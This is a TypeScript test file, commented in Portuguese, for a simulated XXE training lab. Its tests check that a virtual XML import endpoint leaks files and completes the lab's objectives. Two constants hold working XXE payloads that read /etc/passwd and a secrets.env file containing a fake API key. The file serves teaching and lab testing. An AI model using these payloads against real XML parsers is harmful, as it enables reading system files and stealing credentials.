import { describe, expect, it } from 'vitest'
import { VirtualServer } from '../engine'
import { completedObjectiveIds } from '../objectives'
import importadorRaw from '../fixtures/importador-xxe.json'
import type { TranscriptEntry, VirtualRequest, WebLabSpec } from '../types'

const spec = importadorRaw as unknown as WebLabSpec

// Payloads XXE canonicos - devem bater exatamente com o match de body no fixture.
const XXE_PASSWD = '<?xml version="1.0"?><!DOCTYPE nota [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><nota><item>&xxe;</item></nota>'
const XXE_SECRET = '<?xml version="1.0"?><!DOCTYPE nota [<!ENTITY xxe SYSTEM "file:///opt/importador/config/secrets.env">]><nota><item>&xxe;</item></nota>'
const BENIGNO = '<nota><produto>Teclado</produto><valor>120,00</valor></nota>'

// Dirige uma sequencia de requisicoes pelo mesmo servidor (cookie jar
// compartilhado) e devolve o historico no formato que objectives.ts consome.
function drive(reqs: VirtualRequest[]): TranscriptEntry[] {
  const server = new VirtualServer(spec)
  const history: TranscriptEntry[] = []
  reqs.forEach((req, i) => {
    const res = server.handle(req)
    history.push({
      id: `req-${i}`,
      method: req.method,
      path: req.path,
      status: res.status,
      request_body: req.body,
      response_headers: res.headers,
      response_body: res.body,
      timestamp: i
    })
  })
  return history
}

describe('importador-xxe WebLab', () => {
  it('XXE lendo /etc/passwd vaza o arquivo e conclui o objetivo', () => {
    const history = drive([
      { method: 'POST', path: '/importar', body: { xml: XXE_PASSWD } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('root:x:0:0')
    const done = completedObjectiveIds(spec.objectives, history)
    expect(done.has('xxe-ler-passwd')).toBe(true)
    expect(done.has('xxe-ler-segredo')).toBe(false)
  })

  it('XXE lendo o arquivo de segredos vaza a chave e conclui o objetivo', () => {
    const history = drive([
      { method: 'POST', path: '/importar', body: { xml: XXE_SECRET } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('sk_live_effront_2f9a1c7b3d')
    const done = completedObjectiveIds(spec.objectives, history)
    expect(done.has('xxe-ler-segredo')).toBe(true)
    expect(done.has('xxe-ler-passwd')).toBe(false)
  })

  it('importar um XML benigno cadastra a nota sem vazar arquivos', () => {
    const history = drive([
      { method: 'POST', path: '/importar', body: { xml: BENIGNO } }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('Nota importada com sucesso')
    expect(history[0]?.response_body).not.toContain('root:x:0:0')
    expect(history[0]?.response_body).not.toContain('sk_live_effront_2f9a1c7b3d')
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })

  it('abrir o formulario de importacao nao conclui nada', () => {
    const history = drive([
      { method: 'GET', path: '/importar' }
    ])
    expect(history[0]?.status).toBe(200)
    expect(history[0]?.response_body).toContain('Importador de notas')
    expect(completedObjectiveIds(spec.objectives, history).size).toBe(0)
  })
})
